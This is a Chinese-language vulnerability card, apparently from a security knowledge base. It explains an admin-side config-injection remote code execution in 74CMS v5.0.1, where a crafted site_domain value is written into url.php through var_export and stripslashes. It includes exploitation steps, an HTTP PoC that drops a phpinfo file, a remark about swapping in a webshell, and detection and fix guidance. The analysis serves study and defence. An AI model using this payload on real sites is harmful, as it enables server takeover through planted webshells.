---
id: web-php-rce-74cms-site-domain-config-var-export-injection
title: 74CMS v5.0.1 后台 site_domain 配置注入：var_export+stripslashes 写 url.php，直接访问配置执行 getshell
type: scenario
domain: web
path: web/php/rce
technique: 74cms-site-domain-config-var-export-injection
tags:
- php
- 74cms
- cms
- backend
- config-injection
- var-export
- stripslashes
- rce
- getshell
- code-audit
affected_versions: 74CMS v5.0.1（原文明确）
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V997
  verified_at: '2026-11-21T20:21:51+08:00'
  notes: 已对照原文与全部 10 张图核对：图 02 确认 74cms v5.0.1；图 04 POST m=admin&c=config&a=edit 的 site_domain payload 与原文一致；图 05 直接请求 Application/Common/Conf/url.php；图 06 生成 403.php 内容为 <?php phpinfo();?>；图 07 phpinfo 确认 PHP 5.5.9；图 10 url.php 中 SESSION_OPTIONS['domain'] 与 COOKIE_DOMAIN 被注入 file_put_contents，且 base64 的 %2b 落地为 加号，均与卡片一致。I() 过滤链、点号 explode/slice 约束、var_export+stripslashes 双重转义与 update_config 写文件逻辑均与原文源码一致。affected_versions 按原文影响范围保留 74CMS v5.0.1。dedup：与 web-php-rce-var-export-stripslashes-config-injection 同 sink 但入口/参数管线不同，force 入库理由成立。未实跑 PoC。
url: /docs/web/php/rce/web-php-rce-74cms-site-domain-config-var-export-injection/
draft: false
kb_aliases:
- 74CMS 后台 RCE
- 74CMS site_domain 注入
- qscms_site_domain
- update_config 代码注入
- var_export stripslashes
- url.php getshell
---

## 一句话结论

74CMS v5.0.1 后台「网站域名」设置把 `site_domain` 经 `I()` 过滤后写入 PHP 配置 `Application/Common/Conf/url.php`，写文件时使用 `stripslashes(var_export($config, true))`：`var_export` 把字符串中的单引号转义成 `\'`，`stripslashes` 又把反斜杠去掉还原成裸单引号，攻击者提交 `', file_put_contents('403.php',base64_decode('...')),'` 即可闭合配置数组中的字符串注入 PHP 代码；直接访问 `url.php` 时数组字面量被求值，`file_put_contents` 执行并落地 webshell。

## 原理

- **入口**：`/74cms/index.php?m=Admin&c=config&a=edit`（`Application/Admin/Controller/ConfigController.class.php::edit`）在 `IS_POST` 时读取 `$site_domain = I('request.site_domain','','trim')`。
- **I() 的过滤链**：`I()` 把显式过滤方法与默认过滤拼接为 `trim,htmlspecialchars`；先 `trim` 去两侧空白，再 `htmlspecialchars`（旧版 PHP 默认 `ENT_COMPAT`，只编码 `&`、`"`、`<`、`>`，**不编码单引号**），所以 payload 中的单引号存活。随后 `trim($site_domain,'/')` 去掉首尾 `/`，`str_replace('http://','')` 等替换不影响 payload。
- **点号分段的约束**：代码用 `array_slice(explode('.', $str), -2, 2)` 取最后两段再 `implode('.')` 并前缀 `.`——payload 中只能出现一个点号（如 `403.php`），这样 explode 恰好两段、slice -2 保留全部、implode 后原串不变；点号过多会导致 payload 被截断。
- **写文件双重转义**：`update_config($config, CONF_PATH.'url.php')`（`Application/Common/Controller/BackendController.class.php`）执行 `file_put_contents($config_file, "<?php \nreturn " . stripslashes(var_export($config, true)) . ";", LOCK_EX)`。`var_export` 输出 PHP 数组字面量且把值里的 `'` 转义成 `\'`；`stripslashes` 删除反斜杠后，单引号重新变成裸引号——等于把安全转义撤销，攻击者的 `', 函数调用, '` 成为合法 PHP 表达式。
- **触发执行**：配置文件位于 Web 根下 `Application/Common/Conf/url.php`，直接请求它会由 PHP 解析执行；`return array(...)` 的数组字面量在构造时对元素求值，注入的 `file_put_contents(...)` 立即执行，写出 403.php 等 webshell。其他会 `require` 该配置的页面同样触发。

## 触发条件

- 74CMS v5.0.1，攻击者已登录后台管理员。
- `Application/Common/Conf/url.php` 存在且 Web 进程可写；配置目录未被 Web 服务器禁止直接访问（`url.php` 可被 HTTP 请求）。
- 站点 PHP 的 `htmlspecialchars` 默认不编码单引号（旧版 PHP `ENT_COMPAT`；PHP 8.1 起默认包含 `ENT_QUOTES`，该 payload 会失效，需要另找绕过）。
- 输入值未做严格域名白名单校验。

## 利用步骤

1. 登录后台，打开「全局 → 网站设置 → 保存网络配置」并抓包（`m=Admin&c=config&a=edit`）。
2. 将 `site_domain` 改为 `', file_put_contents('403.php',base64_decode('PD9waHAgcGhwaW5mbygpOz8+')),'` 并提交；`PD9waHAgcGhwaW5mbygpOz8+` 为 `<?php phpinfo();?>` 的 base64。
3. 请求 `/74cms/Application/Common/Conf/url.php` 使注入代码执行，当前目录生成 `403.php`。
4. 访问 `403.php` 验证 phpinfo；实战把 base64 内容换成一字马并写入可访问目录，getshell。

## PoC

```text
POST /74cms/index.php?m=Admin&c=config&a=edit HTTP/1.1
Content-Type: application/x-www-form-urlencoded

site_domain=', file_put_contents('403.php',base64_decode('PD9waHAgcGhwaW5mbygpOz8%2b')),'
```

```text
GET /74cms/Application/Common/Conf/url.php   -> 执行注入的 file_put_contents
GET /74cms/403.php                           -> phpinfo
```

## 变体与关联

- 与 [[web-php-rce-var-export-stripslashes-config-injection]] 同一 sink（`var_export` 后 `stripslashes` 的配置代码注入），但入口与处理链不同：该卡是后台伪静态 URL 后缀直接进入 `update_config`；本卡是 74CMS `site_domain` 先经 `I()`（trim+htmlspecialchars）、去首尾 `/`、按点号分段/重组（限制只能有一个点），再进入同一 `update_config` 写 `url.php`，并靠直接访问配置文件触发。属于同一缺陷模式在不同 CMS/参数管线下的实例。
- 变体：若 `htmlspecialchars` 配置为 `ENT_QUOTES`，可尝试其它不依赖单引号的语法位置（数组键、注释行）或绕过 I() 的过滤；点号多于一个时需调整 payload 使最后两段重组后仍完整。
- 同 CMS 相关：74CMS 另有后台分类编辑 SQL 注入、ThinkPHP 模板 include RCE 等入口，均可作为后台权限的来源/后续利用。

## 检测与防御

- 检测：后台 config 保存请求中 `site_domain` 含单引号、括号、`base64_decode`、`file_put_contents`；保存后紧跟对 `Application/Common/Conf/url.php` 的 HTTP 请求；配置目录出现 `phpinfo()`/`eval(` 等函数调用；新增未知 PHP 文件。
- 修复：不要对 `var_export` 结果做 `stripslashes`；`site_domain` 用严格域名正则白名单校验（只允许 `[a-z0-9.-]`），配置写入改用 JSON/常量数组且不生成可执行代码；配置文件移出 Web 根或禁止 HTTP 直接访问；配置目录不可写。
- 加固：后台强口令与访问控制、配置变更审计；PHP 使用 `ENT_QUOTES` 等更严格默认过滤只能缓解、不能替代对危险配置写入的修复。
